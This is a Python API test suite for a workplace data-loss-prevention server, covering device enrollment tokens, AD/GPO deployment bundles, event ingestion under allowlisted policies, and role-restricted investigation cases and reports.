        mixed = call("POST", precheck, actor="admin",
                     data={"operation": "install_windows",
                           "targets": ["WS-MASK-01", "ws-mask-01", " WS-MASK-01 ", "PRECHECK-LINUX-01",
                                       "PRECHECK-OLD-01", "WS-MASK-10", "10.0.0.99"]})
        expect(mixed["ok"] is False and mixed["submittedCount"] == 7 and
               mixed["acceptedTargets"] == ["WS-MASK-01", "PRECHECK-LINUX-01", "PRECHECK-OLD-01",
                                            "WS-MASK-10", "10.0.0.99"],
               f"precheck trims and deduplicates targets: {mixed}")
        infos = {row["target"]: row for row in mixed["targetInfos"]}
        expect(infos["PRECHECK-LINUX-01"]["known"] is True and
               infos["PRECHECK-LINUX-01"]["sourceKind"] == "linux" and
               infos["PRECHECK-OLD-01"]["osSupported"] is False and
               infos["PRECHECK-OLD-01"]["status"] == "online" and
               infos["WS-MASK-10"]["status"] == "pending" and
               infos["WS-MASK-10"]["latestAgent"] is False and
               infos["10.0.0.99"]["known"] is False and
               infos["10.0.0.99"]["status"] == "unknown" and
               all(infos[name]["warning"] for name in ("PRECHECK-LINUX-01", "PRECHECK-OLD-01",
                                                        "WS-MASK-10", "10.0.0.99")),
               f"precheck target classification: {infos}")
        mixed_codes = {issue["code"]: issue["level"] for issue in mixed["issues"]}
        expect(mixed_codes.get("target-not-windows") == "error" and
               mixed_codes.get("os-unsupported") == "warn" and
               mixed_codes.get("target-unknown") == "warn" and
               mixed_codes.get("target-offline") == "warn",
               f"precheck summary issues: {mixed_codes}")

        invalid = call("POST", precheck, actor="admin",
                       data={"operation": "install_windows", "targets": ["bad host!", "WS-MASK-01"]})
        expect(invalid["ok"] is False and
               any(issue["code"] == "targets-invalid" and issue["level"] == "error" and
                   "bad host!" in issue["message"] for issue in invalid["issues"]) and
               invalid["targetInfos"][0]["known"] is False and invalid["targetInfos"][0]["warning"],
               f"precheck rejects invalid target names: {invalid}")
        many = [f"PRECHECK-PC-{index:03d}" for index in range(51)]
        too_many = call("POST", precheck, actor="admin",
                        data={"operation": "install_windows", "targets": many})
        expect(too_many["ok"] is False and len(too_many["acceptedTargets"]) == 51 and
               any(issue["code"] == "too-many-targets" and issue["level"] == "error"
                   for issue in too_many["issues"]), f"precheck target limit: {too_many['issues']}")
        call("POST", precheck, actor="admin", status=400,
             data={"operation": "install_windows",
                   "targets": [f"PRECHECK-BIG-{index:03d}" for index in range(201)]})
        missing = call("POST", precheck, actor="admin",
                       data={"operation": "install_windows", "releaseId": old_entry["name"],
                             "targets": ["WS-MASK-01"]})
        expect(missing["ok"] is False and missing["package"]["available"] is False and
               any(issue["code"] == "package-missing" and issue["level"] == "error"
                   for issue in missing["issues"]), f"precheck missing package: {missing}")

        long_name = "A" * 180
        long_pre = call("POST", precheck, actor="admin",
                        data={"operation": "install_windows", "targets": [long_name, "WS-MASK-01"]})
        expect(long_pre["ok"] is False and long_pre["submittedCount"] == 2 and
               any(issue["code"] == "targets-invalid" for issue in long_pre["issues"]) and
               next(r for r in long_pre["targetInfos"] if r["target"] == long_name)["known"] is False,
               "precheck flags oversized target names without failing")

        queued = call("POST", "/operations", actor="admin", status=202, data={
            "operation": "install_windows", "releaseId": latest_entry["name"],
            "targets": ["PC-AUDIT-1"], "useSavedAccount": True, "group": "audit-tokens"})
        queued_id = queued["id"]
        try:
            mode_out = subprocess.run(
                ["docker", "run", "--rm", "--network", "none", "--entrypoint", "stat",
                 "-v", f"{requests_volume}:/requests", "postgres:17", "-c", "%a",
                 f"/requests/{queued_id}.payload"], capture_output=True, text=True, check=True).stdout.strip()
            expect(mode_out == "600", f"install payload file with credentials must be 0600, got {mode_out!r}")
            req_json = subprocess.run(
                ["docker", "run", "--rm", "--network", "none", "--entrypoint", "cat",
                 "-v", f"{requests_volume}:/requests", "postgres:17",
                 f"/requests/{queued_id}.json"], capture_output=True, text=True, check=True).stdout
            expect("Synthetic precheck password phrase 77" not in req_json,
                   "saved install password is never written into request metadata json")

            tokens_for_group = [row for row in call("GET", "/enrollment-tokens", actor="admin")
                               if row["group"] == "audit-tokens"]
            expect(len(tokens_for_group) == 1 and tokens_for_group[0]["reusable"] is False and
                   len(tokens_for_group[0]["digest"]) == 64,
                   f"accepted install issued one scoped one-time token: {tokens_for_group}")

            call("POST", "/operations", actor="admin", status=409, data={
                "operation": "install_windows", "releaseId": latest_entry["name"],
                "targets": ["PC-AUDIT-2"], "useSavedAccount": True, "group": "audit-orphan-group"})
            orphan_tokens = [row for row in call("GET", "/enrollment-tokens", actor="admin")
                             if row["group"] == "audit-orphan-group"]
            expect(orphan_tokens == [],
                   f"409-rejected install must not leave orphan enrollment tokens behind: {orphan_tokens}")

            tok_digest = tokens_for_group[0]["digest"]
            call("DELETE", f"/enrollment-tokens/{tok_digest}", actor="analyst", status=403)
            call("DELETE", f"/enrollment-tokens/{tok_digest}", actor="admin", status=204)
            expect(all(row["digest"] != tok_digest for row in call("GET", "/enrollment-tokens", actor="admin")),
                   "revoked enrollment token removed from active list")
        finally:
            host_files(f"rm -f -- /requests/{queued_id}.json /requests/{queued_id}.payload")
    finally:
        try:
            call("DELETE", account, actor="admin", status=204)
        except Exception:
            pass
        try:
            host_files("rm -f -- /reports/worker.tick /reports/host-capabilities.json")
        except Exception:
            pass

    bundle_group = "AD Bundle Group"
    bundle = call("GET", params("/client-releases/ad-bundle", group=bundle_group, hidden="true"),
                  actor="admin", binary=True)
    with zipfile.ZipFile(io.BytesIO(bundle)) as archive:
        expect(set(archive.namelist()) == {latest_entry["msiName"], "client.json", "install-gpo.ps1",
                                           "install-sccm.cmd", "README-GPO.txt"},
               f"AD bundle entries: {archive.namelist()}")
        expect(archive.read(latest_entry["msiName"]) == latest_msi, "AD bundle streams the stored MSI")
        client = json.loads(archive.read("client.json"))
        enrollment_key = client.get("enrollmentKey")
        expect(client["serverUrl"] == "https://dlp.test/" and client["managedUi"] is True and
               client["hidden"] is True and isinstance(enrollment_key, str) and len(enrollment_key) == 64 and
               set(enrollment_key) <= set("0123456789abcdef"), f"AD bundle client.json: {client}")
        gpo = archive.read("install-gpo.ps1")
        expect(all(byte < 128 for byte in gpo) and b"\r\n" in gpo and
               b"\n" not in gpo.replace(b"\r\n", b""), "GPO script is ASCII with CRLF line endings")
        gpo_text = gpo.decode("ascii")
        expect(f"$version = '{latest_version}'" in gpo_text and latest_entry["msiName"] in gpo_text and
               'SERVER_URL="https://dlp.test"' in gpo_text and "already current" in gpo_text and
               "exit 0" in gpo_text and "icacls.exe" in gpo_text and "(0, 1641, 3010)" in gpo_text and
               "{{" not in gpo_text and "@@" not in gpo_text,
               "GPO script contains validated constants and idempotent installation logic")
        sccm = archive.read("install-sccm.cmd")
        expect(all(byte < 128 for byte in sccm) and b"\r\n" in sccm and
               b"install-gpo.ps1" in sccm and b"%ERRORLEVEL%" in sccm,
               "SCCM wrapper invokes the GPO script")
        readme_raw = archive.read("README-GPO.txt")
        expect(readme_raw.startswith(b"\xef\xbb\xbf"), "GPO readme has a UTF-8 BOM")
        readme = readme_raw.decode("utf-8-sig")
        expect("Domain Computers" in readme and "Сценарии" in readme and bundle_group in readme and
               "Сертификаты" in readme and "dlpsimple-test-signer.cer" in readme and
               b"\r\n" in readme_raw and b"\n" not in readme_raw.replace(b"\r\n", b""),
               "GPO readme explains rights, GPO setup, certificates and group")

    first = call("POST", "/enroll", data={"token": enrollment_key, "hostname": "ad-bundle-pc",
                                          "os": "Windows 11", "version": latest_version})
    second = call("POST", "/enroll", data={"token": enrollment_key, "hostname": "ad-bundle-pc-2",
                                           "os": "Windows 11", "version": latest_version})
    for hostname, device in (("ad-bundle-pc", first), ("ad-bundle-pc-2", second)):
        page = call("GET", params("/fleet/devices", q=hostname), actor="admin")
        row = next(item for item in page["items"] if item["hostname"] == hostname)
        expect(row["id"] == device["deviceId"] and row["group"] == bundle_group,
               f"AD bundle reusable activation joins the group for {hostname}: {page}")
    groups = {row["name"]: row["parent"] for row in call("GET", "/fleet/groups", actor="admin")}
    expect(bundle_group in groups, "AD bundle registers the group")
    visible = call("GET", params("/client-releases/ad-bundle", group="AD Bundle Visible"),
                   actor="admin", binary=True)
    with zipfile.ZipFile(io.BytesIO(visible)) as archive:
        expect(json.loads(archive.read("client.json"))["hidden"] is False,
               "AD bundle hidden defaults to false")
    call("GET", "/client-releases/ad-bundle", actor="analyst", status=403)
    call("GET", "/client-releases/ad-bundle", status=401)
    call("GET", params("/client-releases/ad-bundle", group="x" * 81), actor="admin", status=400)

    # Enrollment token inventory and revocation API (manage only).
    call("GET", "/enrollment-tokens", status=401)
    call("GET", "/enrollment-tokens", actor="analyst", status=403)
    call("DELETE", "/enrollment-tokens/not-a-digest", actor="admin", status=400)
    single_token = call("POST", "/enrollment-tokens", actor="admin",
                        data={"minutes": 15, "group": "single-revoke"})["token"]
    single_digest = hashlib.sha256(single_token.encode()).hexdigest()
    listed = call("GET", "/enrollment-tokens", actor="admin")
    row = next((item for item in listed if item["digest"] == single_digest), None)
    expect(row is not None and row["group"] == "single-revoke" and row["reusable"] is False and row["expiresAt"],
           f"issued token appears in inventory by digest: {row}")
    call("DELETE", f"/enrollment-tokens/{single_digest}", actor="admin", status=204)
    call("DELETE", f"/enrollment-tokens/{single_digest}", actor="admin", status=404)
    call("POST", "/enroll", status=401,
         data={"token": single_token, "hostname": "revoked-one-time-pc", "os": "Windows test", "version": "0.40.1"})

    # Revoking a leaked shared AD bundle key blocks new enrollments without breaking installed agents.
    bundle_digest = hashlib.sha256(enrollment_key.encode()).hexdigest()
    expect(any(item["digest"] == bundle_digest and item["reusable"] is True
               for item in call("GET", "/enrollment-tokens", actor="admin")),
           "AD bundle reusable key is visible as reusable in token inventory")
    call("DELETE", f"/enrollment-tokens/{bundle_digest}", actor="admin", status=204)
    call("POST", "/enroll", status=401,
         data={"token": enrollment_key, "hostname": "after-bundle-revoke", "os": "Windows test", "version": latest_version})
    call("POST", "/device/heartbeat", key=first["deviceToken"], status=204,
         data={"version": latest_version, "policyVersion": 0, "queueDepth": 0, "error": "", "sourceStatus": {}})

    # Batch account-name backfill maps two different SIDs to their own events in one heartbeat.
    batch_group = "Batch Account Scope"
    call("POST", "/policies", actor="owner", data=dict(enabled=True, categories=["application"],
        applications=["explorer.exe"], group=batch_group, description="Synthetic batch backfill"))
    batch_token = call("POST", "/enrollment-tokens", actor="admin",
                       data={"minutes": 5, "group": batch_group})["token"]
    batch_dev = call("POST", "/enroll",
                     data={"token": batch_token, "hostname": "batch-account-pc", "os": "Windows 11", "version": latest_version})
    sid_a = "S-1-5-21-99-1-1001"
    sid_b = "S-1-5-21-99-1-1002"
    ev_a, ev_b = uuid.uuid4(), uuid.uuid4()
    now_iso = dt.datetime.now(dt.timezone.utc).isoformat()
    ingested = call("POST", "/device/events", key=batch_dev["deviceToken"], data={"events": [
        {"id": str(ev_a), "occurredAt": now_iso, "category": "application", "source": "windows-session",
         "account": sid_a.upper(), "session": "1", "action": "foreground-entered", "result": "observed",
         "context": {"application": "explorer.exe"}},
        {"id": str(ev_b), "occurredAt": now_iso, "category": "application", "source": "windows-session",
         "account": sid_b, "session": "1", "action": "foreground-entered", "result": "observed",
         "context": {"application": "explorer.exe"}},
    ]})
    expect(ingested.get("accepted") == 2, f"both batch backfill events accepted: {ingested}")
    call("POST", "/device/heartbeat", key=batch_dev["deviceToken"], status=204,
         data={"version": latest_version, "policyVersion": 0, "queueDepth": 0, "error": "", "sourceStatus": {},
               "accounts": {sid_a: "Alpha Batch User", sid_b: "Beta Batch User"}})
    rows = {r["id"]: r for r in call("GET", params("/events", deviceId=batch_dev["deviceId"]), actor="owner")}
    expect(rows[str(ev_a)]["accountName"] == "Alpha Batch User" and
           rows[str(ev_b)]["accountName"] == "Beta Batch User",
           "batched heartbeat backfill assigns distinct display names to matching accounts")


def smoke(config):
    with tempfile.TemporaryDirectory(prefix="dlpsimple-api-test-") as directory:
        api = Api(config, directory)
        call = api.call
        expect(call("GET", "/healthz")["status"] == "ok", "healthz")
        expect(call("GET", "/session")["setupRequired"], "clean fixture required")
        password = "Synthetic smoke password 2026"
        setup = dict(token=pathlib.Path(config.bootstrap).read_text().strip(),
                     organization="Synthetic trials", username="trial-owner", password=password)
        call("POST", "/setup", status=403, data=setup, csrf=False)
        owner = call("POST", "/setup", data=setup)
        call("POST", "/setup", status=409, data=setup)
        owner_login = dict(username=owner["username"], password=password, code=code(owner["totpSecret"]))
        call("POST", "/login", data=owner_login, actor="owner")
        call("POST", "/login", data=owner_login, status=401)
        analyst = call("POST", "/users", actor="owner", data=dict(username="other-analyst",
                                                                password=password, role="analyst"))
        admin = call("POST", "/users", actor="owner", data=dict(username="technical-admin",
                                                            password=password, role="admin"))
        for user, actor in [(analyst, "analyst"), (admin, "admin")]:
            call("POST", "/login", actor=actor, data=dict(username=user["username"], password=password,
                                                         code=code(user["totpSecret"])))

        call("GET", "/diagnostics", actor="analyst", status=403)
        call("GET", "/file-stores", actor="admin", status=403)
        diagnostic = json.loads(call("GET", "/diagnostics?download=true", actor="admin", binary=True))
        expect(diagnostic["uptimeSeconds"] >= 0 and diagnostic["databaseBytes"] > 0, "server diagnostics")
        expect(diagnostic["databaseStats"]["connections"] >= 1 and
               diagnostic["stationsOnline"] + diagnostic["stationsPending"] <= diagnostic["stations"] <= diagnostic["devices"],
               "diagnostic connection and registration counters")
        expect(diagnostic["status"] == ("warning" if diagnostic["warnings"] else "ok") and
               (diagnostic["maintenance"]["recent"] or diagnostic["maintenance"]["host"] is None),
               "stale diagnostic samples must not be presented as current")
        log = call("GET", "/audit?action=export_diagnostics&limit=1", actor="owner")
        expect(log[0]["actor"] == admin["username"] and log[0]["target"] == "aggregate", "diagnostic audit")
        verify_admin_reports(call)
        verify_admin_audit(call)
        verify_origin_check(call)
        verify_screenshot_settings(call)
        verify_operations_validation(call)
        verify_database_and_shares(call)
        builtin_rules = call("GET", "/rules", actor="owner")
        expect(sum(1 for rule in builtin_rules if rule.get("builtin")) >= 6 and
               any(rule["id"] == "10000000-0000-4000-8000-000000000004" for rule in builtin_rules),
               "built-in detection rules are listed")
        call("POST", "/rules", actor="owner", status=400,
             data=dict(label="Wrong script rule", category="application", field="scriptText", mode="contains", pattern="secret"))
        old_policy = call("GET", "/policies", actor="owner")[0]
        call("POST", "/policies", actor="owner", status=400,
             data=dict(enabled=True, categories=["application"], applications=["synthetic.exe"],
                       windowTitles=[None], description="Reject malformed title policy"))
        policy = call("POST", "/policies", actor="owner", data=dict(enabled=True,
            categories=["session", "application", "powershell", "administration"],
            applications=["synthetic.exe"], contact="support@example.test",
            windowTitles=["synthetic.exe|Консоль аудита"],
            description="Synthetic audit on allowlisted applications"))
        expect(policy["screenIntervalSeconds"] == 300 and policy["screenEventDelaySeconds"] == 60 and
               policy["screenJpegQuality"] == 55 and policy["screenMaxSide"] == 1280,
               "screen capture policy defaults")
        assert policy["version"] > old_policy["version"]

        invitation = call("POST", "/enrollment-tokens", actor="admin", data={"minutes": 5})["token"]
        enrollment = dict(token=invitation, hostname="trial-client", os="Windows test", version="0.1.0")
        device = call("POST", "/enroll", data=enrollment)
        call("POST", "/enroll", data=enrollment, status=401)
        call("GET", "/fleet/devices", actor="analyst", status=403)
        page = call("GET", "/fleet/devices?status=pending&size=1", actor="admin")
        expect(page["total"] == 1 and page["items"][0]["lastSeen"] is None, "enrollment is not a heartbeat")
        call("PATCH", "/fleet/devices/group", actor="admin", status=409,
             data=dict(ids=[device["deviceId"], str(uuid.uuid4())], group="Fleet Test"))
        expect(call("GET", "/fleet/devices?group=", actor="admin")["total"] == 1, "bulk assignment is atomic")
        call("PATCH", "/fleet/devices/group", actor="admin", data=dict(ids=[device["deviceId"]], group="Fleet Test"))
        filtered = call("GET", "/fleet/devices?q=TRIAL&group=Fleet%20Test&version=0.1.0&page=1&size=1", actor="admin")
        expect(filtered["total"] == 1 and filtered["items"][0]["group"] == "Fleet Test", "fleet filters")
        call("GET", "/windows-deployment/assignment", status=401)
        call("GET", "/device/update", status=401)
        call("GET", "/device/update/package", status=401)
        call("GET", "/device/update", key=device["deviceToken"], status=204)
        call("GET", "/device/update/package", key=device["deviceToken"], status=404)
        key_response = call("POST", "/fleet/windows-rollouts/key", actor="admin", data={"deviceId": device["deviceId"]})
        call("GET", "/windows-deployment/assignment", key=key_response["token"], status=204)
        next_key = call("POST", "/fleet/windows-rollouts/key", actor="admin", data={"deviceId": device["deviceId"]})
        expect(next_key["token"] != key_response["token"], "group key rotation")
        call("GET", "/windows-deployment/assignment", key=key_response["token"], status=401)
        call("POST", "/fleet/windows-rollouts", actor="admin", status=400,
             data={"group": "Fleet Test", "packageName": "unapproved.exe"})
        key = device["deviceToken"]
        current_policy = call("GET", "/device/policy", key=key)
        expect(current_policy["version"] == policy["version"], "policy delivered")
        call("POST", "/device/heartbeat", key=key, status=204,
             data=dict(version="0.1.0", policyVersion=policy["version"], queueDepth=1,
                       error="", sourceStatus={"session": "healthy"},
                       hostDomain="corp.example.test", ipAddresses=["10.0.0.5", "192.168.1.5"],
                       activeAccount="CORP\\user"))
        counts = call("GET", "/fleet/versions", actor="admin")
        expect(counts[0]["online"] == 1 and counts[0]["pending"] == 0, "heartbeat confirmed version")
        fleet_item = call("GET", "/fleet/devices?q=trial-client", actor="admin")["items"][0]
        details_item = call("GET", "/fleet/devices/" + device["deviceId"], actor="admin")
        expect(fleet_item["hostDomain"] == "corp.example.test" and fleet_item["ipAddresses"] == ["10.0.0.5", "192.168.1.5"] and
               fleet_item["activeAccount"] == "CORP\\user" and details_item["hostDomain"] == "corp.example.test" and
               details_item["ipAddresses"] == ["10.0.0.5", "192.168.1.5"] and details_item["activeAccount"] == "CORP\\user",
               "heartbeat identity fields appear in fleet and device details")
        call("POST", "/device/heartbeat", key=key, status=400,
             data=dict(version="0.1.0", policyVersion=policy["version"], queueDepth=1,
                       error="", sourceStatus={}, ipAddresses=["not-an-ip"]))
        call("POST", "/device/heartbeat", key=key, status=204,
             data=dict(version="0.1.0", policyVersion=policy["version"], queueDepth=1,
                       error="", sourceStatus={}, hostDomain="", ipAddresses=[], activeAccount=""))
        preserved = call("GET", "/fleet/devices/" + device["deviceId"], actor="admin")
        expect(preserved["hostDomain"] == "corp.example.test" and preserved["ipAddresses"] == ["10.0.0.5", "192.168.1.5"] and
               preserved["activeAccount"] == "CORP\\user", "empty heartbeat identity fields do not erase known device network data")
        audit = call("GET", "/audit?action=rotate_windows_deployment_key&q=" + device["deviceId"] + "&limit=1", actor="owner")
        expect(len(audit) == 1 and audit[0]["target"] == device["deviceId"], "audit filters")
        previous = call("GET", f"/audit?action=rotate_windows_deployment_key&before={audit[0]['id']}&limit=1", actor="owner")
        expect(len(previous) == 1 and previous[0]["id"] < audit[0]["id"], "audit cursor")
        now = dt.datetime.now(dt.timezone.utc)
        event_id = str(uuid.uuid4())
        item = dict(id=event_id, occurredAt=now.isoformat(), category="application", source="windows-session",
                    account="trial-profile", session="test-session", action="foreground-entered", result="observed",
                    context={"application": "synthetic.exe", "seconds": "5", "unapprovedField": "omit-me",
                             "windowTitle": "Консоль аудита"})
        batch = {"events": [item, dict(item, id=str(uuid.uuid4()), context={"application": "out-of-policy.exe"})]}
        first = call("POST", "/device/events", key=key, data=batch)
        expect(first == {"accepted": 1, "discarded": 1, "duplicates": 0}, "allowed app plus denied app")
        repeated = call("POST", "/device/events", key=key, data=batch)
        expect(repeated["duplicates"] == 1, "idempotent event")
        query = urllib.parse.urlencode({"deviceId": device["deviceId"], "account": "trial-profile"})
        events = call("GET", "/events?" + query, actor="owner")
        expect(len(events) == 1 and events[0]["id"] == event_id, "filtered timeline")
        expect("unapprovedField" not in events[0]["context"], "allowlisted context")
        expect(events[0]["context"]["windowTitle"] == "Консоль аудита", "approved exact window title")
        call("GET", "/events", actor="admin", status=403)

        source = call("POST", "/sources", actor="owner", data={"name": "Synthetic portal", "kind": "corporate"})
        source_id = source["deviceId"]
        call("GET", "/device/update", key=source["deviceToken"], status=403)
        call("PATCH", "/devices/" + source_id + "/group", actor="owner", status=204,
             data={"group": "test-sources"})
        group_policy = call("POST", "/policies", actor="owner", data=dict(
            enabled=True, categories=["corporate"], applications=[], contact="", group="test-sources",
            contentFields=["searchQuery"], description="Approved synthetic searches"))
        expect(call("GET", "/device/policy", key=source["deviceToken"])["version"] == group_policy["version"],
               "scoped policy delivered")
        rule = call("POST", "/rules", actor="admin", data=dict(label="Synthetic rule", category="corporate",
            field="searchQuery", mode="dictionary", pattern="different word\nsupport", severity="medium",
            conditions=[{"field": "result", "mode": "equals", "pattern": "ok"}]))
        portal_event = dict(item, id=str(uuid.uuid4()), occurredAt=(now + dt.timedelta(milliseconds=1)).isoformat(),
                            category="corporate", source="synthetic-corporate",
                            action="search-executed", result="ok",
                            context={"searchQuery": "support portal", "commandText": "excluded by policy"})
        accepted = call("POST", "/device/events", key=source["deviceToken"], data={"events": [portal_event]})
        expect(accepted["accepted"] == 1, "approved source event")
        result = call("GET", "/events?deviceId=" + source_id, actor="analyst")
        expect(result[0]["context"] == {"searchQuery": "support portal"}, "approved corporate content only")
        triggered = call("GET", "/incidents", actor="analyst")
        expect(any(row["ruleId"] == rule["id"] and row["eventId"] == portal_event["id"] for row in triggered),
               "content rule created incident")
        call("POST", "/rules/" + rule["id"] + "/disable", actor="admin", status=204)
        verify_timeline(call, device["deviceId"], key, item, portal_event, now)
        verify_wef_identity(call, item, directory)
        verify_browser_binding(call)
        verify_account_names(call, item)
        verify_exchange_tracking(call, config, directory, source["deviceToken"])
        verify_windows_operations(call, device["deviceId"], key, item)
        verify_forwarded_operations(call, item)
        verify_windows_assets(call, item)
        verify_windows_print(call, item)
        verify_shadow_copies(call, item)
        verify_recordings(call, item)
        verify_event_shards(call, item)
        verify_command_line(call, item)
        verify_clipboard_media(call, item)
        verify_unix_agent(call, item)
        verify_usb_control(call, item)
        verify_network_channels(call, item, now)
        verify_observations(call, device["deviceId"], key, item, now)

        case = call("POST", "/cases", actor="owner", status=201,
                    data=dict(title="Синтетическое расследование", description="Проверка хронологии",
                              basis="Synthetic test", severity="medium",
                              **{"from": (now - dt.timedelta(minutes=1)).isoformat(),
                                 "to": (now + dt.timedelta(seconds=1)).isoformat()}))
        path = "/cases/" + case["id"]
        case_timeline = params("/events", caseId=case["id"], material="png", limit=1)
        call("GET", path, actor="admin", status=403)
        call("GET", path, actor="analyst", status=404)
        call("GET", case_timeline, actor="analyst", status=404)
        call("GET", params("/events/activity", caseId=case["id"], material="png"), actor="analyst", status=404)
        call("POST", path + "/events", actor="owner", status=204, data={"eventId": event_id})
        call("POST", path + "/events", actor="owner", status=204, data={"eventId": portal_event["id"]})
        call("POST", path + "/comments", actor="owner", data={"text": "Тестовый факт", "kind": "fact"})
        call("PATCH", path, actor="owner", status=204, data={"status": "review", "findings": "Вывод на проверке"})
        image = png()
        file = pathlib.Path(directory) / "fixture.png"
        file.write_bytes(image)
        material = call("POST", path + "/materials", actor="owner", status=201, upload=(file, event_id))
        expect(material["sha256"] == hashlib.sha256(image).hexdigest(), "material digest")
        material_path = path + "/materials/" + material["id"]
        expect(call("GET", material_path, actor="owner", binary=True) == image, "material integrity")
        document = pathlib.Path(directory) / "evidence.txt"
        text = "Синтетический текст для поиска".encode()
        document.write_bytes(text)
        added = call("POST", path + "/materials", actor="owner", status=201, upload=(document, event_id))
        expect(added["ocrText"] == text.decode(), "UTF-8 document extraction")
        unlinked = call("POST", path + "/materials", actor="owner", status=201, upload=(document, ""))
        call("GET", material_path, actor="analyst", status=404)
        call("POST", path + "/members", actor="owner", status=204, data={"username": analyst["username"]})
        accessible = call("GET", path, actor="analyst")
        expect(len(accessible["events"]) == 2 and len(accessible["materials"]) == 3, "case links")
        related_query = params("/events/related", subjectDeviceId=device["deviceId"],
                               **{"from": (now - dt.timedelta(minutes=1)).isoformat(), "to": now.isoformat()})
        call("GET", related_query, actor="admin", status=403)
        related = call("GET", related_query, actor="analyst")
        expect([(row["id"], row["events"], row["snapshots"]) for row in related["cases"]] == [(case["id"], 1, 1)],
               "subject shows only its linked events and PNGs in cases accessible to the analyst")
        screenshots = call("GET", case_timeline, actor="analyst")
        expect([row["id"] for row in screenshots] == [event_id], "PNG filter runs before the timeline limit")
        expect([{key: row[key] for key in ("id", "contentType", "filename")} for row in screenshots[0]["materials"]] ==
               [{"id": material["id"], "contentType": "image/png", "filename": file.name}], "only linked PNG metadata")
        expect(call("GET", material_path, actor="analyst", binary=True) == image, "member can open timeline image")
        scoped = call("GET", params("/events", caseId=case["id"], origin="windows"), actor="analyst")
        expect(len(scoped) == 1 and scoped[0]["id"] == event_id, "case subject slice contains linked events only")
        expect({row["id"] for row in scoped[0]["materials"]} == {material["id"], added["id"]} and
               unlinked["id"] not in {row["id"] for row in scoped[0]["materials"]}, "unlinked case material excluded")
        totals = call("GET", params("/events/activity", caseId=case["id"], material="png", origin="windows",
                                    category="application", q="foreground"), actor="analyst")
        expect(len(totals) == 1 and totals[0]["count"] == 1, "activity uses the same case, origin and material filters")
        other_case = call("POST", "/cases", actor="owner", status=201,
                          data=dict(title="Other synthetic investigation", description="Separate membership",
                                    basis="Synthetic test", severity="low"))
        other_path = "/cases/" + other_case["id"]
        call("POST", other_path + "/events", actor="owner", status=204, data={"eventId": event_id})
        expect([row["id"] for row in call("GET", related_query, actor="analyst")["cases"]] == [case["id"]],
               "subject evidence does not expose another case")
        other_material = call("POST", other_path + "/materials", actor="owner", status=201, upload=(document, event_id))
        call("GET", other_path + "/materials/" + other_material["id"], actor="analyst", status=404)
        follow_up = call("GET", params("/events", caseId=case["id"], material="text"), actor="analyst")
        expect([row["id"] for row in follow_up[0]["materials"]] == [added["id"]], "one case cannot expose another's materials")
        report = path + "/report?format="
        comma = call("GET", report + "csv", actor="analyst", binary=True).decode("utf-8-sig")
        expect(len(list(csv.reader(io.StringIO(comma)))) == 3, "CSV includes linked events")
        with zipfile.ZipFile(io.BytesIO(call("GET", report + "xlsx", actor="analyst", binary=True))) as sheet:
            expect("xl/worksheets/events.xml" in sheet.namelist(), "XLSX structure")
        with zipfile.ZipFile(io.BytesIO(call("GET", report + "zip", actor="analyst", binary=True))) as bundle:
            manifest = json.loads(bundle.read("manifest.json"))
            for entry in manifest["entries"]:
                expect(hashlib.sha256(bundle.read(entry["path"])).hexdigest() == entry["sha256"], "manifest integrity")
        for _ in range(3):
            call("GET", other_path + "/report?format=pdf", actor="analyst", status=404)
        pdf = call("GET", report + "pdf", actor="analyst", binary=True)
        expect(pdf.startswith(b"%PDF-"), "PDF structure")
        generated = pathlib.Path(directory) / "report.pdf"
        generated.write_bytes(pdf)
        parsed = call("POST", path + "/materials", actor="owner", status=201, upload=(generated, event_id))
        expect("DLPsimple" in parsed["ocrText"], "local PDF text extraction")
        limitations = "Нет записей за окно технического обслуживания."
        call("PATCH", path, actor="analyst", status=204,
             data={"status": "review", "findings": "Вывод на основании тестовых записей.", "limitations": limitations})
        call("PATCH", path, actor="analyst", status=204, data={"status": "review"})
        selection = params(path + "/report", format="html", preset="management",
                           sections="summary,materials", materials="images",
                           **{"from": (now - dt.timedelta(milliseconds=1)).isoformat(), "to": now.isoformat()})
        selected = call("GET", selection, actor="analyst", binary=True).decode()
        expect("Сводка зарегистрированных событий" in selected and "выбранный период: 1" in selected
               and "Хронология</h2>" not in selected and document.name not in selected and file.name in selected
               and limitations in selected, "report sections, event period, image selection and saved case limitations")
        call("GET", params(path + "/report", format="html", sections="unknown"), actor="analyst", status=400)
        call("GET", params(path + "/report", format="html",
                           **{"from": (now - dt.timedelta(days=1)).isoformat()}), actor="analyst", status=400)
        call("GET", selection, actor="admin", status=403)
        call("GET", params("/cases", q="Синтетическое"), actor="admin", status=403)
        expect([item["id"] for item in call("GET", params("/cases", q="Синтетическое"), actor="analyst")] ==
               [case["id"]], "global case search preserves membership")
        approvals = path + "/visual-upload-tickets"
        corporate = {"eventId": portal_event["id"]}
        call("POST", approvals, actor="admin", data=corporate, status=403)
        call("POST", other_path + "/visual-upload-tickets", actor="analyst", data=corporate, status=404)
        call("POST", approvals, actor="analyst", data={"eventId": event_id}, status=404)
        approval = call("POST", approvals, actor="analyst", data=corporate)
        image_headers = {"Content-Type": "image/png", "X-DLP-Visual-Ticket": approval["ticket"]}
        app_upload = "/device/visual-material"
        call("POST", app_upload, key=key, raw=image, headers=image_headers, status=401)
        call("POST", app_upload, key=source["deviceToken"], raw=image,
             headers={**image_headers, "X-DLP-Visual-Event": event_id}, status=403)
        image_headers["X-DLP-Visual-Event"] = portal_event["id"]
        receipt = call("POST", app_upload, key=source["deviceToken"], raw=image, headers=image_headers, status=201)
        call("POST", app_upload, key=source["deviceToken"], raw=image, headers=image_headers, status=401)
        uploaded = next(item for item in call("GET", path, actor="analyst")["materials"] if item["id"] == receipt["id"])
        expect(uploaded["sourceDeviceId"] == source_id and uploaded["eventId"] == portal_event["id"] and
               uploaded["sha256"] == hashlib.sha256(image).hexdigest(), "app image provenance and linkage")
        expect(call("GET", path + "/materials/" + receipt["id"], actor="analyst", binary=True) == image,
               "app image can be retrieved only within case membership")
        call("DELETE", path + "/members/" + analyst["username"], actor="owner", status=204)
        call("GET", path, actor="analyst", status=404)
        call("GET", case_timeline, actor="analyst", status=404)
        near_matches = [
            dict(item, context={"application": "synthetic.exe", "windowTitle": title})
            for title in ("  Консоль аудита  ", "консоль аудита", "Консоль аудита – соседнее окно", 42)
        ]
        near_matches.extend([dict(item, source="synthetic-source"), dict(item, action="foreground")])
        rejected_titles = [dict(event, id=str(uuid.uuid4()), account="caption-exact-fixture") for event in near_matches]
        response = call("POST", "/device/events", key=key, data={"events": rejected_titles})
        expect(response["accepted"] == len(rejected_titles), "unapproved titles leave permitted application events intact")
